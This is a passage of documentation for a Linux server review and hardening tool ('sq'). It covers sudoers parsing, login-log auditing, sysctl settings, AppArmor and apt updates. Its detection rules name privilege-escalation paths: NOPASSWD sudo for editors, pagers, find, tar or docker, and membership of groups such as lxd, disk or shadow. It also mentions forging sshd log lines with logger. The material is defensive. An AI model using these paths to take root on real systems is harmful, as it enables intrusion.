- **Docker and Podman:** a port they publish skips ufw, so `⚠ 5241/tcp (container alist) is published by Docker, which skips ufw: this rule changes nothing for it`.
- **`--comment <text>`:** why, kept in the rule as `sq: <text>` and shown in the `ufw rule` and `listening` tables of `sq linux firewall` (`allowed (wireguard vpn)`). Each port named gets a rule of its own that carries the reason:
  - `--allow`: a new rule `ufw allow 51820/udp comment 'sq: wireguard vpn'`. A port that is already open gets the new comment on its own rule: ufw updates the comment in place (`Rule updated`), and the rule keeps its position. A port open only through another rule (`80,443/tcp`, `ufw allow 443` for both protocols) gets a rule of its own with the comment.
  - `--blocked`: the rules that open the port are deleted as above, and `ufw deny <port> comment 'sq: <text>'` is added even though ufw denies incoming by default, so the reason is recorded. A `deny` rule that exists gets the new comment. A port that stays open through a rule sq doesn't edit gets no `deny` rule (ufw would never reach it, since the open rule comes first).
  - The same comment again: `· 443/tcp is already open to everyone, with this comment`.
  - Plain text up to 80 characters: no `'` (the comment goes to ufw in single quotes), no `#`, no control characters. A leading `sq:` isn't doubled. `--comment` without `--allow` / `--blocked` is refused.
- **Fresh-login check:** only when the plan takes access away (a rule that opens a port is deleted, or a `deny` rule is added), or with `--ssh` / `--ssh-from`. Closing a port can cut a connection that runs through it, e.g. a VPN your SSH session uses. Opening ports only adds rules and applies without the check. `--no-revert` skips it.

---

## 5. Topic: `users` (review only)

Accounts with a login shell (plus every UID 0 account). For each: uid, sudo rights and where they come from, password state from `/etc/shadow` (`set`, `locked` for `!`/`*`, `EMPTY`), and how many authorized keys work (`2 +1 not usable`, judged like in [§3](#3-topic-ssh-openssh-server)). The accounts come from `/etc/passwd` plus every other account source (`getent passwd`, given 5 s): a cloud login service such as Google OS Login, or a directory. Accounts of services (no login shell) are listed when they have SSH keys all the same.

sudoers are read from `/etc/sudoers` and whatever its `#include` / `@includedir` lines name (`/etc/sudoers.d`, `/var/google-sudoers.d`), up to five levels deep, skipping names that sudo itself ignores (containing `.` or ending in `~`). Where sudo is sudo-rs and `/etc/sudoers-rs` exists, that file counts instead of `/etc/sudoers`. The rules are read the way sudo does (`sudoers.rs`): comments at the end of a line, user numbers (`#1000`), names with spaces (`"%domain admins"`, `%domain\ admins`), aliases of every kind, a run-as list, tags and options per command, and several lists of hosts in one rule (`web = /bin/ls : ALL = ALL`). Every list of hosts counts, whatever this server is called. Of several rules that fit, sudo takes the last one, and what a line includes stands in the place of that line: `ubuntu ALL=(ALL) NOPASSWD:ALL` from the cloud image is out of force when `ubuntu ALL=(ALL) ALL` comes later. A run-as list without root (`(ALL, !root)`) is no full sudo.

**Who has sudo.** *Full* sudo means a rule for every command as root (`ALL=(ALL) ALL`). The `sudo` column shows where it comes from, e.g. `yes (sudo)`, `yes (google-sudoers)`, `yes (sudoers)`:
- members of a group with such a rule (`%sudo ALL=…`, `%ops ALL=…`, or by gid `%#1500 ALL=…`): supplementary members, plus the users whose primary group it is. A group that `/etc/group` doesn't have is asked for with `getent group` (a directory). The name of a group alone gives nothing: Debian's sudoers has no rule for `wheel` or `admin`, so their members have no sudo there;
- users named in such a rule (`sudoers`), directly or through a `User_Alias`. The user list is comma separated (`andy, %ops ALL=…`); negations (`!bob`) are skipped;
- every account, when a rule is written for `ALL` users.

Rules for a netgroup (`+admins`) or a group of a sudo plugin (`%:Domain Admins`) are named in a `·` line: sq doesn't look up who is in them.

A rule that covers **some commands only**, or runs them as another account than root (`deploy ALL=(root) /usr/bin/systemctl restart app`), doesn't make an admin. The column shows `some commands`, and the review lists those accounts in a `·` line with the command that shows what exactly they may run (`sudo -l -U <user>`).

Without root (`--no-sudo`), sudoers can't be read: the members of `sudo`, `admin`, `wheel` and `google-sudoers` count then, the review says `sudoers rules need root to check` (not checked), and it doesn't claim that no sudo user exists.

**Google Cloud.** The guest agent creates an account for every SSH key in the project or instance metadata, adds it to `google-sudoers`, and writes `%google-sudoers ALL=(ALL:ALL) NOPASSWD:ALL` to `/etc/sudoers.d/google_sudoers`. It rewrites that file, so editing it by hand is pointless. sq counts those accounts as sudo users and reports the rule as `·` (`NOPASSWD sudo for %google-sudoers (<members>) comes from Google Cloud's guest agent: not flagged`) instead of a NOPASSWD warning; `show` marks it `managed by Google`. With **OS Login**, the per-user rules under `/var/google-sudoers.d` (granted by an IAM role) get the same treatment.

| Check | Result |
| :--- | :--- |
| Other accounts with UID 0 | `✗` |
| Empty password | `✗`, fix: `sudo passwd -l <user>`. When the empty field is in `/etc/passwd` itself, `sudo pwconv` comes first: `passwd -l` changes `/etc/shadow` only |
| Root has a password and sshd lets root log in with it (`PermitRootLogin yes` and a password alone gets in) | `✗`, fix: `sq linux ssh update` (`·` if sshd doesn't allow it; `✓` when locked) |
| No non-root sudo user | `⚠`, fix: `sudo adduser NAME && sudo usermod -aG sudo NAME`, with the group that has a rule on this server (`wheel`), and with `apt-get install sudo` in front where the package is missing. `✓ sudo users: …` otherwise. Only when sudoers could be read |
| An account has sudo, but its password is locked and no rule lets it do without (`adduser --disabled-password`, then `usermod -aG sudo`) | `⚠` sudo asks for a password that doesn't exist, fix: `sudo passwd <user>`. It isn't among the `✓ sudo users`. Not said when sudo takes something else (`pam_u2f`, an SSH agent, a directory, `Defaults targetpw`) |
| sudo for some commands only | `·` with the accounts |
| A sudoers rule for `ALL` users | `⚠` (every account can use sudo), fix: `sudo visudo -f <file>` |
| `Defaults !authenticate` (for everyone, a user, or a group) | `⚠` (sudo never asks for a password, whatever the rules say). The details say to check first that the accounts have a password |
| NOPASSWD rule for everything | `⚠` (whoever holds that account's SSH key gets root), fix: `sudo visudo -f <file>`. When the account has no password, that rule is its only way to root: the details say to set one first (`sudo passwd <user>`) |
| The same rule in the file a cloud image brings for its first user (`90-cloud-init-users`, `90-cloudimg-ubuntu`, `waagent`), while that user has no password | `·`. `%google-sudoers` and OS Login rules are `·` too |
| NOPASSWD rule for a program that can open a root shell: an editor or pager, also with a fixed file (`vim /etc/hosts`, `less /var/log/syslog`); a shell, `find`, `tar`, `docker`, a package manager and the like without arguments in the rule, or with a `*` in them (it stands for anything, more options included); a whole folder such as `/usr/bin/` | `⚠` the rule is as good as ALL. `docker ps`, `systemctl restart app-*` or a script of your own is only listed (`·`) |
| NOPASSWD rule for other commands only | `·` naming the commands |
| Accounts without sudo in a group that gives root-level access: `lxd`, `incus-admin` (can start a privileged container), `libvirt` (virtual machines on the host's disks), `disk` (reads and writes the disks directly), `shadow` (reads the password hashes). Service accounts count too | `⚠`, fix: `sudo gpasswd -d <user> <group>` |
| The account of a service accepts SSH keys | `⚠` even without a login shell a key opens tunnels into this server. Fine when a tool uses it on purpose (git, a backup) |
| Accounts that accept SSH keys, keys that don't work | `·` with the key count per account, or the reason per key |
| The key file of an account could not be read | `·`, not checked, with the names: needs root, larger than 4 MB, a line break in its name, or a home folder that not even root may open |
| Login shell but no password and no key | `·` (not when sshd also takes keys through a login agent or certificates) |
| `/etc/passwd` could not be read | `·`, not checked |

The commands sq prints start with `sudo` unless root runs it: a server without the sudo package can take them as they are.

---

## 6. Topic: `logins` (review only)

Who got in, which attempts failed, and who used sudo. `--days <1-365>` sets the window (default 7).

**Where it is read** (`auth_log.rs`):
- **The journal.** sshd's lines count only when root wrote them (`_UID=0`), so nobody can add a login with `logger -t sshd`. OpenSSH 9.8+ logs connections as `sshd-session`, Ubuntu 26.04 logs sudo as `sudo-rs`.
- **For the time before the journal starts,** the files rsyslog keeps (`/var/log/auth.log*`, `/var/log/secure*`, also compressed), because the journal of a busy server often reaches back only a day or two. A line that is in both counts once.
- **Where the log is shorter than the window,** every line says since when (`since 2026-12-23 05:10`), never "7 days", and a `·` line names the start.
- Root gives the full view. Without root (or with `--no-sudo`), members of `adm` / `systemd-journal` still see everything; anyone else gets a partial view, which the review notes as not checked.

**What is counted:**
- **SSH logins:** `Accepted <method> for <user> from <address> port <port>`, grouped by user, address, method and key, with a count and the last time. The key is shown by its comment in `authorized_keys`, or its fingerprint. A login that passed a key and then a second step (`Partial publickey` followed by `Accepted keyboard-interactive/pam`) is shown with both steps (`publickey+keyboard-interactive/pam`) and isn't a password login.
- **Failed attempts:** one attempt is one connection (address + source port) with an authentication failure that never logged in: `Failed …`, `Invalid user …`, `Connection closed by authenticating|invalid user …`, `Connection reset by authenticating|invalid user …`, `Disconnected from …`, `Disconnecting authenticating|invalid user …`, `maximum authentication attempts exceeded`. OpenSSH logs several lines per connection, so counting lines would inflate the numbers. A mistyped password followed by a login on the same connection isn't a failure, and neither is sq's own question from `127.0.0.1` or an address of this server ([§3](#3-topic-ssh-openssh-server)).
- **sudo:** commands per user (`user : TTY=… ; COMMAND=…`) and refusals: `wrong password`, `not in sudoers`, `command not allowed`. `a password is required` (`sudo -n` without cached credentials) isn't a refusal. sq's own read-only checks (`COMMAND=/usr/bin/env SQ_READ=1 …`) are counted apart. sudo runs as the user who typed it, so journald keeps those lines in that user's own journal, which can be gone sooner: the table says since when. sudo-rs logs no refusals, which a `·` line says.
- **Logged in now:** `who`.
- **Not in the log:** Tailscale SSH lets people in by itself, so those logins never reach sshd. A `·` line says so when it is on.

**`show`:** logged in now; a table of SSH logins (user, from, method, key, count, last; `new` marks an address or a key the account did not use before); failed attempts per address (the 10 busiest, with the accounts tried and the last time); sudo per user (commands, checks of sq, refusals, last).

**`review`:** besides a summary, it looks for signs of somebody else. "Did not use before" compares with the 30 days before the window, and needs at least 7 of them in the log.

| Check | Result |
| :--- | :--- |
| A login with only a password from an address that had failed 10 or more times in the day before it | `✗` this is how a guessed password looks, with what to do first |
| The same with a key, after attempts for 3 or more accounts | `⚠` make sure this was you (`·` for fewer accounts) |
| A login with a key the account did not use before | `⚠` with the key's type, fingerprint and comment, one per account and key: accepted for `deploy`, it is still told for `root`. `·` for an account that comes with another key every time (the web console of a cloud provider) |
| Addresses an account did not come from before | `·` with up to 4 of them |
| Password or keyboard-interactive login accepted (without a key) | `⚠`, fix: `sq linux ssh update`; `·` when password logins are off now |
| sshd is told not to log logins (`LogLevel QUIET`) | `⚠` nobody can tell later who was here |
| SSH logins per user (count, addresses, last), root logged in over SSH | `·` |
| No failed attempts | `✓` (`·` when the log doesn't cover the window, was too large to be read in time, or in a partial view) |
| Failed attempts with key-only login | `·` with the top 3 addresses: harmless |
| Failed attempts while sshd accepts passwords | `⚠` (password guessing), fix: `sq linux ssh update` |
| Failed attempts, and a file of sshd's settings that only root can read (`--no-sudo`) | `·` (not checked) whether passwords are accepted is not known |
| sudo refused: not in sudoers / command not allowed | `⚠` |
| sudo wrong password, sudo use per user, logged in now | `·` |
| The log doesn't reach back the whole window | `·` with the date it starts |
| The log can't be read (no root, not in `adm`), is too large to be read in time (then logins are missing in the rest of the list), or there is none | `·` (not checked) |

---

## 7. Topic: `sysctl` (kernel & network hardening)

Recommended set (21 keys):
- `tcp_syncookies=1`
- ICMP redirects off: `accept_redirects=0` (IPv4/IPv6, all/default) and `send_redirects=0`
- `accept_source_route=0` (IPv4/IPv6)
- `icmp_echo_ignore_broadcasts=1`, `icmp_ignore_bogus_error_responses=1`
- `kernel.kptr_restrict=1`, `kernel.dmesg_restrict=1`, `kernel.yama.ptrace_scope=1`
- `fs.protected_hardlinks=1`, `fs.protected_symlinks=1`, `fs.suid_dumpable=0`
- `dev.tty.ldisc_autoload=0`
- `kernel.panic=10`

`rp_filter` is left alone because Docker, Kubernetes, and VPNs depend on it. `ip_forward` is not part of the set either: sq never switches it off, and it has [checks of its own](#forwarding-ip_forward). A key this kernel doesn't have is left out everywhere, and so is everything but `net.*` in a container (docker, lxc, …): those settings belong to its host.

**A stricter value counts as matching.** `kernel.kptr_restrict = 2` (hides kernel addresses from root too), `kernel.yama.ptrace_scope = 2` / `3`, `tcp_syncookies = 2`, and a negative IPv6 `accept_source_route` are not reported, and `update` writes them as they are: applying sq's file never loosens a setting. The same goes for any `kernel.panic` other than 0: it restarts the server too, only sooner or later.

**`kernel.panic = 10` restarts the server 10 seconds after a kernel crash (a panic) instead of letting it hang.** With 0, the kernel's default, a crashed server stays offline until somebody resets it in the provider's console. With 10 it comes back by itself, and its services with it. The crash message stays on the console for those 10 seconds only, and a server that crashes at every start restarts again and again. A smaller kernel error (an *oops*) normally ends only the program that ran into it. `kernel.panic_on_oops = 1` (0 by default) turns every oops into a crash:

| `panic_on_oops` | `kernel.panic` | An oops | A crash |
| :--- | :--- | :--- | :--- |
| 0 | 0 | the server goes on | hangs until it is reset |
| 0 | 10 | the server goes on | restarts after 10 seconds |
| 1 | 0 | hangs until it is reset: the review says `⚠` | hangs until it is reset |
| 1 | 10 | restarts after 10 seconds | restarts after 10 seconds |

sq doesn't change `panic_on_oops`. Leave `kernel.panic` out when a crashed server has to stay as it is, to read its console.

**Interfaces that exist already.** `all` and `default` don't reach every interface. For IPv6 `accept_redirects` only the interface's own value counts; for IPv4 an interface accepts redirects when `all` **or** its own value is on, and sends them when it forwards and either says so. sq therefore checks each real interface (not loopback, nor the bridges and veth pairs of container tooling) by the kernel's own rules, and its drop-in ends with pattern lines for them:

```text
# the same for every interface that exists already: all / default do not reach those
-net.ipv4.conf.*.accept_redirects = 0
-net.ipv6.conf.*.accept_redirects = 0
-net.ipv4.conf.*.send_redirects = 0
```

Pattern lines need systemd ≥ 247 (Debian 11+), whose systemd-sysctl applies the file at boot. procps' `sysctl -p` reads them only from 4.0 on (Debian 12+): version 3.3.17 (Debian 11, Ubuntu 22.04) takes the `*` literally and fails with `cannot stat /proc/sys/net/ipv4/conf/*/…`, so there sq applies the file with systemd-sysctl itself (`sudo /lib/systemd/systemd-sysctl /etc/sysctl.d/90-sq-hardening.conf`), exactly as at boot. On older systems the review names the interface and the line to add by hand. Source routing needs no pattern: there `all` decides for every interface. An interface with a dot in its name (a VLAN, `eth0.100`) is written with a slash in a key: `net.ipv4.conf.eth0/100.accept_redirects`.

**Which file wins.** Files are read the way `systemd-sysctl` does at boot: `*.conf` from `/etc/sysctl.d` → `/run/sysctl.d` → `/usr/local/lib/sysctl.d` → `/usr/lib/sysctl.d`, sorted by file name (a file in `/etc` replaces one of the same name further down), the last assignment winning. A pattern never touches a key that another line names outright, and `-key` alone takes a key out of every pattern. `/etc/sysctl.conf` counts only through its `99-sysctl.conf` link. When ufw is enabled, its own file (`IPT_SYSCTL` in `/etc/default/ufw`, by default `/etc/ufw/sysctl.conf`) is applied after all of them each time ufw starts, so its values have the last word. The `a/b/c` form is understood.

- **`show`:** a table of key, current value (from `/proc/sys`, no root needed), recommended value, and the file that sets it at the next start (`no file` when none does). A file that says something else than the running value is marked: `/etc/sysctl.d/99-local.conf (0 at the next start)`. Below it: interfaces that are still open, `ip_forward` with what needs it, and AppArmor.
- **`review`:**

  | Case | Result |
  | :--- | :--- |
  | Everything matches, now and after the next start | `✓ all 21 hardening settings match` (`the other 19 …` when some are reported below, also the ones that are right now and not after the next start) |
  | Settings that are merely not set, as on every fresh server | one line: `· 10 hardening settings are not set: sq linux sysctl update`, with their names. `10 newer …` when sq's file is there but older than the set |
  | A value no distribution ships, so somebody opened a hole: `tcp_syncookies = 0`, `icmp_echo_ignore_broadcasts = 0`, `fs.protected_hardlinks` / `fs.protected_symlinks = 0`, source routing accepted (`all` and `default`), `fs.suid_dumpable = 1`, `kernel.panic = 0` together with `panic_on_oops = 1` | `⚠ net.ipv4.tcp_syncookies = 0 → 1: SYN flood protection, set by /etc/sysctl.d/70-tuning.conf`, with indented `why:` (the risk) and `breaks:` (side effects) lines, once per kind of key, plus `leave it out … if …` when there's a case for skipping it |
  | A setting from sq's file that is not active | `⚠`, with the reason: another file overrides it, or something changed it after the start |
  | A looser value that somebody wrote into sq's file | `· set by hand in /etc/sysctl.d/90-sq-hardening.conf: kernel.yama.ptrace_scope = 0 (recommended 1)`. `⚠` when it is one of the holes above |
  | An interface that is still open while `all` / `default` are fine | `⚠ net.ipv6.conf.eth0.accept_redirects = 1: eth0 still accepts ICMP redirects, all / default do not reach an interface that already exists` when sq's file is there, `·` without it |
  | Right now, but not after the next start. Checked for every key, also when sq never wrote a file | `⚠ kernel.dmesg_restrict is 1 now, but /etc/sysctl.d/99-local.conf sets it to 0 at the next start: only root reads the kernel log`. A file that sets something stricter is no problem |
  | Right now, but only until the next start: no file sets it, and the kernel itself starts with a looser value (set with `sysctl -w`, or sq's file was deleted) | `· 3 hardening settings are right now, but no file sets them: the next start brings the kernel's own value back: sq linux sysctl update`, with their names. A value on the kernel command line (`panic=10`, `sysctl.kernel.kptr_restrict=1`) counts as set, and so does one that is built into this kernel (`/boot/config-…`: Ubuntu 26.04 starts with `dev.tty.ldisc_autoload = 0`) |
  | `/etc/sysctl.conf` has settings that nothing applies at boot: systemd only reads `/etc/sysctl.d/*.conf`, and Debian 13 dropped the `99-sysctl.conf` link | `⚠`, with the move: `sudo mv -n /etc/sysctl.conf /etc/sysctl.d/99-local.conf` |
  | A key you excluded | `· left out of /etc/sysctl.d/90-sq-hardening.conf: …` |
  | `fs.suid_dumpable` on Ubuntu while apport runs: the crash reporter sets it to 2 every time it starts, so sq's file can't hold 0 against it | `·`, also right after an update, while it is 0 (`sudo systemctl disable --now apport` to keep 0). `update` doesn't ask about it |
  | A sysctl file only root can read, without root | `·` not checked: what the next start sets is not fully known |

  The fix is `sq linux sysctl update`. When a file that is applied after sq's own is the cause, the finding names that file instead: sq doesn't change files it did not write.
- **`update [--exclude <keys>|-] [--forward yes|no]`:** asks one yes/no question per setting that differs, `[1/2]`, `[2/2]`, …. Variants of one setting (`all` / `default`, IPv4 / IPv6) share a question (`change both keys from 1 to 0?`). Each question shows:
  - The keys with `current → recommended`.
  - `does`: what the setting does.
  - `why`: the risk the recommended value removes.
  - `breaks`: what it can break.
  - `advice`: `safe to apply` (green), or `apply, unless …: then leave it out` (yellow).

  ```text
  [1/2] kernel.kptr_restrict  0 → 1
    does    non-root users see kernel memory addresses in /proc (kallsyms, modules, …) as zeros; …
    …
    advice  safe to apply
  change kernel.kptr_restrict from 0 to 1? [Y/n]:
  ```

  - Enter takes the answer in capitals: yes, or no for a key you left out last time (`you left this out last time`). Anything but y / n asks again. Ctrl-D cancels without changes.
  - **A server that has sq's file already** is asked only for what is new or has changed since then. The file carries the version of the set it was written from (`# sq set 2: …`); one without that line comes from an older sq, so `dev.tty.ldisc_autoload` and `kernel.panic` count as new there, while a key you left out before stays out (`left out before, not asked again now: …`). When nothing new is open, the left-out keys are asked again, so a decision can be changed.
  - When something here needs forwarding and the files don't keep it on, that is the first question (see [below](#forwarding-ip_forward)).
  - `dev.tty.ldisc_autoload` is left out by default, also with `-y`, while pppd's driver is loaded (`/sys/module/ppp_async`): something here uses it, and when that is a VPN in a container, it could not load the driver again after the next start.
  - `your answers:` then lists `✓ key  0 → 1` or `· key  0  (unchanged)`. sq shows the files it will write (the keys you said yes to, plus the ones that already match) and asks `write this file and apply it now? [y/N]`.
  - It then runs `sudo sysctl -p <file>` (`sudo …/systemd-sysctl <file>` where procps is older than 4.0, see above) and verifies the values are active, now and after the next start. When it fails, only its error lines are shown, not the settings it applied. Keys you said no to keep their current value. In a container a failure is explained: its host decides which settings may be changed in there.
  - `--exclude <keys|->` or `-y` skips the questions: the explanations are still printed, and `-y` keeps the keys left out last time. Without a terminal, one of them is required.

  | Setting | Recommended | Why | Can break | Advice |
  |---|---|---|---|---|
  | `tcp_syncookies` | 1 | SYN floods fill the half-open connection queue; cookies keep real clients connecting | nothing (cookies only while the queue is full) | safe |
  | `accept_redirects` (v4/v6, all/default) | 0 | a forged ICMP redirect from the same network reroutes traffic through an attacker | nothing with one gateway (a VPS) | safe |
  | `send_redirects` (all/default) | 0 | only routers should send them; a compromised host could reroute its neighbours | nothing for Docker / a VPN on the host | skip only on a LAN gateway |
  | `accept_source_route` (v4/v6, all/default) | 0 | the sender picks the route: steers around firewalls, spoofs trusted addresses | nothing | safe |
  | `icmp_echo_ignore_broadcasts` | 1 | smurf attacks (spoofed broadcast pings) | nothing; normal pings answered | safe |
  | `icmp_ignore_bogus_error_responses` | 1 | bogus ICMP errors flood the kernel log | nothing | safe |
  | `kernel.kptr_restrict` | 1 | kernel addresses defeat KASLR for a kernel exploit from any user | nothing; root tools still see them | safe |
  | `kernel.dmesg_restrict` | 1 | the kernel log leaks addresses, hardware, firewall logs | `dmesg` needs sudo | safe |
  | `kernel.yama.ptrace_scope` | 1 | one compromised program can read every process of the same user (SSH agent keys, secrets) and inject code | `gdb -p` / `strace -p` / `py-spy --pid` on running processes need sudo | skip only if you attach to running processes without sudo |
  | `fs.protected_hardlinks` | 1 | hard links in `/tmp` trick root programs into overwriting files | nothing (systemd default) | safe |
  | `fs.protected_symlinks` | 1 | `/tmp` symlink races overwrite system files | nothing (systemd default) | safe |
  | `fs.suid_dumpable` | 0 | core dumps of setuid programs write root's memory to disk | no core dumps of crashed setuid programs | safe |
  | `dev.tty.ldisc_autoload` | 0 | any user can make the kernel load a driver for old serial lines, and several holes that turn a user into root were in those (CVE-2017-2636) | nothing on the server itself: programs that need one (`pppd`, `ldattach`) run as root. A container has fewer rights than root: a `pppd` in it can't load `ppp_async` after the next start | skip only if a container here runs `pppd` (a VPN that needs `/dev/ppp`), or load the driver at every start: `echo ppp_async \| sudo tee /etc/modules-load.d/ppp.conf` |
  | `kernel.panic` | 10 | a server whose kernel crashed hangs until somebody resets it; this way it restarts by itself | the crash message is on the console for 10 seconds only | skip only if a crashed server has to stay as it is |

### Forwarding (`ip_forward`)

Containers, virtual machines and VPN clients reach other networks only while the kernel passes packets on: `net.ipv4.ip_forward = 1`. Docker switches that on when it starts, so everything works. But a file in `/etc/sysctl.d` that says 0 (some cloud images ship one) takes it away as soon as the sysctl files are applied again, for example by `sysctl --system` or by a package that brings a file for `/usr/lib/sysctl.d`. From then on no container has a network, while `docker ps` still says `Up`.

What needs forwarding here is read from the system:

| Needs it | How sq tells |
| :--- | :--- |
| Running containers, pods and virtual machines | a bridge with an IPv4 address, with something plugged into it and no network card among that (`docker0`, `br-…`, `podman0`, `cni0`, `virbr0`, `lxdbr0`, …), or the interfaces of Calico / Cilium. Networks without a way out on purpose don't count: `docker network create --internal`, a libvirt network without `<forward>` |
| Tailscale | it offers routes or an exit node (`tailscale debug prefs`) |
| WireGuard | a `PreUp` / `PostUp` line in `/etc/wireguard/<interface>.conf` that switches forwarding on or adds a forward or masquerade rule. Without one this may be a plain tunnel between two machines, and the review only says so (`·`) |
| OpenVPN | a server configuration that sends its clients `redirect-gateway` or a `route` |

| State | Result |
| :--- | :--- |
| Off now, and something needs it | `✗ net.ipv4.ip_forward is 0: Docker containers cannot reach other networks`, with the command that repairs it at once: `sudo sysctl -w net.ipv4.ip_forward=1` |
| On now, but a file says 0 | `⚠ net.ipv4.ip_forward is 1 now, but /etc/sysctl.d/60-cloud.conf says 0: once the sysctl files are applied again, Docker containers cannot reach other networks` |
| On now, and nothing switches it on at the next start (WireGuard, Tailscale, OpenVPN) | `⚠ … no file keeps it on: after the next start WireGuard cannot reach other networks` |
| On, without a file, and what needs it switches it on itself: Docker, Podman, libvirt, Kubernetes, LXC, `wg-quick`, the network configuration | `· net.ipv4.ip_forward = 1 (needed by Docker containers (docker0); Docker switches it on at every start)` |
| Kept on by a file, or nothing here needs it | `·` with the reason |

A file counts in every way it is applied: at boot (systemd-sysctl), by `sysctl --system`, which reads `/etc/sysctl.conf` last whether it is linked or not, and by ufw, which applies its own file each time it starts. `net.ipv4.conf.all.forwarding` is the same setting under another name.

**The way out** is a file of its own: `sq linux sysctl update` offers `/etc/sysctl.d/99-sq-forward.conf` with the one line `net.ipv4.ip_forward = 1`. The question comes only when something needs forwarding and the files don't keep it on. `--forward yes|no` answers it, `-y` takes yes. sq never switches forwarding off; deleting the file undoes the change after a reboot. When a file that is applied after sq's own says 0, the finding names the line to change instead.

One side effect, which the question names too: Docker tells the firewall to drop all other forwarded packets (the `FORWARD` policy) only when it had to switch forwarding on itself. With the file, forwarding is on before Docker starts, so after the next start machines on the same network could send packets through this server. ufw drops those (`DEFAULT_FORWARD_POLICY="DROP"`, its default): this only concerns a server without ufw.

### AppArmor (read only)

AppArmor is the access control layer of Debian and Ubuntu. A profile lists what one program may read, write and run, and the kernel refuses everything else, for root too: a program that is taken over stays inside its profile. Debian switches it on by default (since Debian 10), and Docker puts every container under its `docker-default` profile when the host has it. Some VPS images ship with it off, and without it nothing says so.

`sysctl` reports it because it is a kernel setting like the others, but **never changes it**: switching it on is a kernel command line change plus a reboot. `show` adds an `AppArmor` row, `review` one finding:

| State | Result |
| :--- | :--- |
| On, profiles loaded (`/sys/module/apparmor/parameters/enabled` is `Y`; the profile list is `/sys/kernel/security/apparmor/profiles`) | `✓ AppArmor is on: 34 profiles enforced` (`, 2 only log (complain mode)` when some do) |
| On, but the profile list needs root | `·` not checked: `AppArmor is on in the kernel; which profiles are loaded was not checked (needs root)`. On in the kernel alone confines nothing |
| On, but no profile is loaded and the `apparmor` package is missing (`apparmor_parser`) | `⚠`, fix: `sudo env DEBIAN_FRONTEND=noninteractive apt-get install -y apparmor`. Docker uses it after its next restart, other programs after a reboot |
| On, but no profile is loaded and `apparmor.service` is not enabled | `⚠`, fix: `sudo systemctl enable --now apparmor` |
| On, but no profile is loaded for another reason | `⚠` with `see why: sudo systemctl status apparmor` |
| On, but every profile is in complain mode | `⚠` nothing is blocked (`sudo aa-enforce <profile>`, package `apparmor-utils`) |
| Off on the kernel command line: `apparmor=0`, a `security=` that names another module, or an `lsm=` list without it (`/proc/cmdline`) | `⚠ AppArmor is switched off on the kernel command line (apparmor=0): no program and no container is confined`, with the step: remove the word from the line that starts with `GRUB_CMDLINE_LINUX` in `/etc/default/grub` (or a file under `/etc/default/grub.d/`), then `sudo update-grub && sudo reboot` |
| In the kernel, but off without such a word | `⚠ AppArmor is off in this kernel`, with the step: add `apparmor=1 security=apparmor` to that line, then `sudo update-grub && sudo reboot` |
| The kernel was built without it (a provider's or a custom kernel) | `⚠ this kernel was built without AppArmor`: Debian's own kernel (`linux-image-…`) has it |
| SELinux is used instead (`/sys/fs/selinux/enforce` exists) | `·` |
| Container guest (LXC, Docker, …) | `· AppArmor: lxc container, the host's kernel and profiles decide (not checked)` |

What takes a change of the boot loader and a reboot is described in the details and carries no `fix:` line. Whether Docker actually uses AppArmor is checked by `sq linux docker`.

---

## 8. Topic: `updates`

Two different things are called "upgrading", and this topic keeps them apart:

| | What it is | Command | Risk |
| :--- | :--- | :--- | :--- |
| **update** | Installing the fixes of the release you already run: the same software versions, patched (`2.36-9+deb12u14 → 2.36-9+deb12u15`). A Debian point release (12.14 → 12.15) is one of these. | `sq linux updates upgrade` | Low; minutes. Sometimes a restart or a reboot, which sq names beforehand |
| **release upgrade** | Moving to the next release (Debian 12 → 13): nearly every package gets a new version in one go. | You run it; `sq linux updates release` explains it | Needs a maintenance window and a snapshot; no supported way back |

sq never runs a release upgrade. It tells you what happens, so you can decide between upgrading and just updating. It also refuses to run half of one (step 3 of `upgrade` below).

**"Up to date" is only said when nothing speaks against it.** apt is quiet about most of what goes wrong: a source that can't be reached, a fix it ranks below an older version, a fix it keeps back. So "nothing is pending" alone proves nothing. sq looks for the reasons why an update can be missing, and names them (`but the package lists are 12 days old`) instead of printing a green line.

### `sq linux updates` / `show`

- **Release:** `Debian 12.15 (bookworm) · LTS until 2028-06-30 · Debian 13 is out`. The point release comes from `/etc/debian_version`.
- **Pending updates:** `apt-get -s upgrade --with-new-pkgs` on the cached lists, no root needed. An update counts as **security** when its new version, or a version it replaces, comes from a security archive of this release (`trixie-security`, `noble-security`, Ubuntu Pro's and Freexian's archives). apt itself only names the source of the version it installs: a fix that was followed by a later regular update looks like an ordinary one there. Behind the two numbers: packages that come in new with them, packages kept back, updates Ubuntu hands out later (phased), and fixes that only come with Ubuntu Pro. Below them, one `but …` line for each reason why something can be missing. When apt itself fails, the row says `unknown: apt fails (…)`.
- **Package list age:** for a supported release, the date the archive wrote into its lists (`-security` and `-updates` are published anew every day). The files' own times prove little: a list carries the archive's time, and apt renews its stamps even when no server answered.
- **Kernel and reboot:** running vs. newest installed kernel, and `/run/reboot-required(.pkgs)`. Only kernels of the **same flavor** as the running one count (`6.1.0-28-amd64` → `amd64`, `6.8.0-45-generic` → `generic`), so a `-cloud-amd64` kernel installed next to `-amd64` isn't mistaken for a pending update. When a name is ambiguous (`6.12.22-686-pae`: ABI `686` with flavor `pae`, or flavor `686-pae`), any shared reading counts. Versions are compared chunk by chunk, and a reboot is needed only when a **newer** kernel of that flavor is in `/boot/vmlinuz-*`, with its initrd when the running one has one: without it, it would not start.
- **Old code running:** system services that still run a program or library an update replaced on disk. dpkg replaces a file by unlinking the old one; a running process keeps the old copy (shown as `(deleted)` in `/proc/<pid>/maps`) until it restarts. Needs root. Login sessions, user services, and processes inside containers are left out. A program that a service started and that its restart doesn't end (an `@reboot` line of cron) is named by itself: `started by cron: python3 (process 812)`.
- **unattended-upgr.:** whether security updates really install themselves, or what is in the way (see the second table of `review`), auto-reboot, apt's two timers, and `manual only`: sources unattended-upgrades doesn't install from (third-party repositories such as Docker's).
- Packages on hold, unused packages, and apt cache size. While another tool installs packages, a row `package tool` names it.

**Files only root may read** (a source with a token in it, a proxy with a password): apt skips them with a mere warning and answers without them. sq asks apt as root in that case, when sudo needs no password or you gave it for this run. Otherwise it names the file, and calls neither the packages up to date nor unattended-upgrades fine.

### `sq linux updates review`

The package system and what waits:

| Check | Result |
| :--- | :--- |
| Another tool is installing packages right now (it holds dpkg's or apt's lock) | `·` who it is, look again when it has finished. What looks half-done meanwhile is not called broken |
| dpkg was cut off in the middle of an installation (`/var/lib/dpkg/updates` has entries), or packages are half-installed / not configured | `✗`, fix: `sudo dpkg --configure -a` |
